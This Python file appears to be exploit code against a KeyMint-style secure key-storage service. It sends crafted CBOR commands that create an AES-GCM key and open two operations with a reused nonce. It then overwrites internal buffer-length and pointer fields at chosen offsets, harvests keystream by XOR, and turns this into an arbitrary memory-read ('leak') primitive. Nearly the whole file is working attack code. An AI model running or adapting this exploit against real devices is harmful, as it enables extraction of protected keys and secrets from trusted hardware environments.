import struct
from km_exp import run_cmd, cbor_uint, cbor_map, cbor_bstr, cbor_arr, make_chars, make_int_arr_cbor
from leak_lib import tag24_bytes, NEG_NONCE


def burst_chars_single(D_rel, words):
    D_rel = int(D_rel)
    assert D_rel % 4 == 0
    C = (D_rel - 0x200) // 4
    assert (D_rel - 0x200) % 4 == 0
    arrA = make_int_arr_cbor([0] * 6 + [130, C & 0xffffffff, (C >> 32) & 0xffffffff])
    arrB = make_int_arr_cbor([w & 0xffffffff for w in words])
    tee = [
        (cbor_uint(0x20000001), arrA),
        (cbor_uint(0x200000cb), arrB),
        (cbor_uint(0x10000002), cbor_uint(32)),
    ]
    return make_chars(tee, [])


class CrossChain:
    def __init__(self, km, D_rel_B, D_rel_L, nonce=b'\x33' * 12):
        self.km = km
        self.D_rel_B = D_rel_B
        self.D_rel_L = D_rel_L
        self.nonce = nonce
        self.known16 = bytes((i * 7 + 3) & 0xff for i in range(16))
        self.KS = bytearray()
        self.ks_rec_end = 0
        self.cur_L = 0

        # 1. Mint GCM decrypt key via GENERATE_KEY
        params = [(0x10000002, 32), (0x30000003, 128), (0x20000001, 1), (0x20000004, 0x20),
                  (0x30000008, 128), (0x20000006, 1), (0x700001f7, 0)]
        body = cbor_map([(cbor_uint(0x16), cbor_uint(len(params)))] +
                        [(cbor_uint(t), cbor_uint(v)) for t, v in params])
        r = run_cmd(km, 0x2108, body, rsp_size=0x8000)
        assert r['status'] == 0, ('gen fail', hex(r['status']))
        self.kb = r['rbody']

        # 2. Two BEGIN handles on same kb + same explicit nonce
        self.h_B = self._begin()[0]
        self.h_L = self._begin()[0]

        # 3. Prime both identically (clean UPDATE with known16 -> overflow_buf holds known16, cursor stays 0)
        for h in (self.h_B, self.h_L):
            self._update(h, self.known16)

    def _begin(self):
        b_op = [(cbor_uint(0x16), cbor_uint(5)),
                (cbor_uint(0x20000001), cbor_uint(1)),
                (cbor_uint(0x20000004), cbor_uint(0x20)),
                (cbor_uint(0x20000006), cbor_uint(1)),
                (cbor_uint(0x300003eb), cbor_uint(128)),
                (NEG_NONCE, cbor_bstr(self.nonce)),
                (cbor_uint(0x17), cbor_bstr(self.kb))]
        bres = run_cmd(self.km, 0x210f, cbor_map(b_op), rsp_size=0x8000)
        assert bres['status'] == 0, ('begin fail', hex(bres['status']), self.km.km_errs[-3:])
        h = struct.unpack('>Q', bres['rbody'][-8:])[0]
        return h, bres

    def _update(self, h, inb, rsp_size=0x20000):
        body = cbor_map([(cbor_uint(0x22), cbor_uint(h)), (cbor_uint(0x23), cbor_bstr(inb))])
        r = run_cmd(self.km, 0x2111, body, rsp_size=rsp_size)
        assert r['status'] == 0, ('update fail', hex(r['status']), self.km.km_errs[-3:])
        return r

    def deliver(self, D_rel, words):
        chars = burst_chars_single(D_rel, words)
        kb_d = cbor_arr([cbor_uint(0x4b4d4b44), cbor_uint(0x400000004), cbor_uint(0), cbor_bstr(chars)])
        r = run_cmd(self.km, 0x210d, cbor_map([(cbor_uint(0x17), cbor_bstr(kb_d))]), rsp_size=0x8000)
        assert r['status'] == 0 and r['fault'] is None, ('deliver fail', hex(r['status']), r['fault'])

    def set_HB_factory_fields(self):
        # mac_len = 0 at l2_B+0x2a8 ; cap=16, used=16 at l2_B+0x2c0 ; ptr at +0x2b8 untouched
        self.deliver(self.D_rel_B + 0x2a8, [0, 0])
        self.deliver(self.D_rel_B + 0x2c0, [16, 0, 16, 0])

    def factory_extend(self, min_needed):
        in_len = 0x3f00
        while self.ks_rec_end < min_needed:
            self.set_HB_factory_fields()
            inb = bytes(((i * 13 + 5) & 0xff) for i in range(in_len))
            r = self._update(self.h_B, inb)
            out = tag24_bytes(r)[0]
            assert len(out) == 16 + in_len, ('factory out len', len(out))
            seg = bytes(a ^ b for a, b in zip(out[:16], self.known16)) + bytes(a ^ b for a, b in zip(out[16:], inb))
            self.KS.extend(seg)
            self.ks_rec_end += len(seg)
        assert self.ks_rec_end == len(self.KS)

    def leak(self, L, P=None, in_len=16):
        """Leak L raw bytes. If P is None, leaves l2_L+0x2b8 pointer untouched (over-read from overflow_buf)."""
        self.factory_extend(self.cur_L + L + in_len)
        if P is None:
            self.deliver(self.D_rel_L + 0x2a8, [0, 0])
            self.deliver(self.D_rel_L + 0x2c0, [L & 0xffffffff, (L >> 32) & 0xffffffff, L & 0xffffffff, (L >> 32) & 0xffffffff])
        else:
            plo = P & 0xffffffff
            phi = (P >> 32) & 0xffffffff
            lo = L & 0xffffffff
            hi = (L >> 32) & 0xffffffff
            self.deliver(self.D_rel_L + 0x2a8, [0, 0, 0, 0, plo, phi, lo, hi, lo, hi])
        r = self._update(self.h_L, b'\x00' * in_len)
        out = tag24_bytes(r)[0]
        ks_slice = bytes(self.KS[self.cur_L:self.cur_L + L])
        raw = bytes(a ^ b for a, b in zip(out[:L], ks_slice))
        self.cur_L += L + in_len
        return raw, r
